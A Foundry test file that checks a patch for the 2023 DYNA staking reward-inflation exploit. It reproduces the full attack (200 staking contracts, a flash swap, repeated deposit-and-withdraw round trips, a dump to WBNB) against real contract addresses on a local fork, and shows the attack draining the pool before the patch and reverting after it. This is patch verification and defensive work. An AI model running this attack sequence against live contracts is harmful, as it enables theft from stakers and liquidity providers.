// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the DYNA / StakingDYNA (Feb 2023) reward-inflation exploit.
//
// The fix (patch/fix.diff): StakingDYNA.deposit() on an existing staker first books the
// interest earned so far into pendingReward and sets lastProcessAt to now, and only then
// adds the top-up to principal. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/...) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-02-DYNA_exp --match-path test/DYNA_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IStakingDYNALike {
    function deposit(uint256 _stakeAmount) external;
    function redeem(uint256 _redeemAmount) external;
    function apr() external view returns (uint256);
    function getInterest(address _staker) external view returns (uint256);
    function getStakeDetail(address _staker)
        external
        view
        returns (uint256 principal, uint256 pendingReward, uint256 lastProcessAt, uint256 firstStakeAt);
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IERC20Like constant DYNA = IERC20Like(0x5c0d0111ffc638802c9EfCcF55934D5C63aB3f79);
IERC20Like constant WBNB = IERC20Like(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IStakingDYNALike constant STAKING = IStakingDYNALike(0xa7B5eabC3Ee82c585f5F4ccC26b81c3Bd62Ff3a9);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPairLike constant PAIR = IPairLike(0xb6148c6fA6Ebdd6e22eF5150c5C3ceE78b24a3a0);

/// Same as StakingReward in test/DYNA_exp.sol: one staking position per contract.
contract PatchStakingReward {
    address immutable owner;

    constructor(address _owner) {
        owner = _owner;
        DYNA.approve(address(STAKING), type(uint256).max);
    }

    function deposit(uint256 amount) external {
        STAKING.deposit(amount);
    }

    function withdraw(uint256 amount) external {
        STAKING.redeem(amount);
        DYNA.transfer(owner, DYNA.balanceOf(address(this)));
    }
}

contract DYNAPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa7b5eabc3ee82c585f5f4ccc26b81c3bd62ff3a9.hex";
    uint256 constant ONE_YEAR = 365 days;

    PatchStakingReward[] stakers;
    uint256 flashLoanAmount;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 25_879_486);
        vm.label(address(DYNA), "DYNA");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(STAKING), "StakingDYNA");
        vm.label(address(PAIR), "Pair");
        vm.label(address(ROUTER), "Router");
    }

    function _applyPatch() internal {
        vm.etch(address(STAKING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // ---- the attack from test/DYNA_exp.sol (testExploit), unchanged ----

    function _prepare() internal {
        deal(address(DYNA), address(this), 1001 * 1e18);
        uint256 seed = 1000 * 1e18 / 200;
        for (uint256 i; i < 200; ++i) {
            // CREATE2: anvil_state.json already has code at this contract's plain CREATE
            // addresses (the dumped original run), which makes `new` hit CreateCollision.
            PatchStakingReward s = new PatchStakingReward{salt: bytes32(i + 1)}(address(this));
            DYNA.transfer(address(s), seed);
            s.deposit(seed);
            stakers.push(s);
        }
        DYNA.transfer(address(PAIR), 1);
        DYNA.transfer(tx.origin, 1e17);
        vm.startPrank(tx.origin);
        DYNA.transfer(address(PAIR), 1); // dust sell: starts tx.origin's 24h sold window
        vm.stopPrank();
        vm.warp(block.timestamp + 7 days);
        flashLoanAmount = DYNA.balanceOf(address(PAIR)) - 3;
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        for (uint256 i; i < stakers.length; ++i) {
            uint256 amount = DYNA.balanceOf(address(this));
            DYNA.transfer(address(stakers[i]), amount);
            stakers[i].deposit(amount);
            stakers[i].withdraw(amount);
        }
        DYNA.transfer(address(PAIR), flashLoanAmount * 100_000 / 9975 / 9 + 1000);
    }

    function _dump() internal {
        DYNA.transfer(tx.origin, DYNA.balanceOf(address(this)));
        vm.startPrank(tx.origin);
        DYNA.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(DYNA);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            DYNA.balanceOf(tx.origin), 0, path, address(this), block.timestamp
        );
        vm.stopPrank();
    }

    /// Control: on the original StakingDYNA the attack drains the staking pool and the pair.
    function test_vulnerable_stakingPoolDrained() public {
        _prepare();
        uint256 stakingBefore = DYNA.balanceOf(address(STAKING));
        PAIR.swap(flashLoanAmount, 0, address(this), new bytes(1));
        uint256 stakingLoss = stakingBefore - DYNA.balanceOf(address(STAKING));
        _dump();
        emit log_named_decimal_uint("vulnerable: StakingDYNA DYNA lost", stakingLoss, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB.balanceOf(address(this)), 18);
        assertGt(stakingLoss, 100_000_000e18, "fabricated interest paid out of StakingDYNA");
        assertGt(WBNB.balanceOf(address(this)), 65 ether, "attacker profits ~65.44 WBNB");
    }

    /// The same attack against the patched StakingDYNA: the 200 round trips earn no interest,
    /// so the flash swap cannot be repaid and everything reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        _prepare();
        uint256 stakingBefore = DYNA.balanceOf(address(STAKING));
        uint256 pairDynaBefore = DYNA.balanceOf(address(PAIR));
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        PAIR.swap(flashLoanAmount, 0, address(this), new bytes(1));

        emit log_named_decimal_uint("patched: StakingDYNA DYNA before", stakingBefore, 18);
        emit log_named_decimal_uint("patched: StakingDYNA DYNA after", DYNA.balanceOf(address(STAKING)), 18);
        emit log_named_decimal_uint("patched: attacker DYNA after the revert", DYNA.balanceOf(address(this)), 18);
        assertEq(DYNA.balanceOf(address(STAKING)), stakingBefore, "staking pool keeps its DYNA");
        assertEq(DYNA.balanceOf(address(PAIR)), pairDynaBefore, "pair keeps its DYNA");
        assertEq(WBNB.balanceOf(address(PAIR)), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(WBNB.balanceOf(address(this)), 0, "attacker gains no WBNB");
    }

    /// Without the flash swap: a top-up redeemed in the same block earns only the interest the
    /// old stake really accrued (the per-staker profit the exploit relied on is gone).
    function test_patched_topUpEarnsOnlyFromDepositTime() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(DYNA), alice, 1_000_005e18);
        vm.startPrank(alice);
        DYNA.approve(address(STAKING), type(uint256).max);
        STAKING.deposit(5e18);
        vm.warp(block.timestamp + 7 days);
        uint256 earnedOnSeed = 5e18 * STAKING.apr() * 7 days / ONE_YEAR / 10_000;
        STAKING.deposit(1_000_000e18);
        (uint256 principal, uint256 pending, uint256 lastProcessAt,) = STAKING.getStakeDetail(alice);
        assertEq(principal, 1_000_005e18);
        assertEq(pending, earnedOnSeed, "seed interest booked at top-up");
        assertEq(lastProcessAt, block.timestamp, "clock restarted");
        STAKING.redeem(principal);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: interest paid on same-block top-up", DYNA.balanceOf(alice) - 1_000_005e18, 18);
        assertEq(DYNA.balanceOf(alice), 1_000_005e18 + earnedOnSeed, "only the seed's real interest");
    }

    /// Honest staking still pays the right interest: each tranche earns from its own deposit time.
    function test_patched_stakingStillPaysInterest() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(address(DYNA), bob, 3_000e18);
        vm.startPrank(bob);
        DYNA.approve(address(STAKING), type(uint256).max);
        STAKING.deposit(1_000e18);
        vm.warp(block.timestamp + 30 days);
        STAKING.deposit(2_000e18);
        vm.warp(block.timestamp + 10 days);
        uint256 apr = STAKING.apr();
        uint256 expected = 1_000e18 * apr * 30 days / ONE_YEAR / 10_000 + 3_000e18 * apr * 10 days / ONE_YEAR / 10_000;
        assertEq(STAKING.getInterest(bob), expected, "interest = each tranche x its own time");
        STAKING.redeem(3_000e18);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: bob's interest after 40 days", DYNA.balanceOf(bob) - 3_000e18, 18);
        assertEq(DYNA.balanceOf(bob), 3_000e18 + expected, "principal + earned interest paid out");
        (uint256 principal, uint256 pending,,) = STAKING.getStakeDetail(bob);
        assertEq(principal, 0);
        assertEq(pending, 0);
    }
}
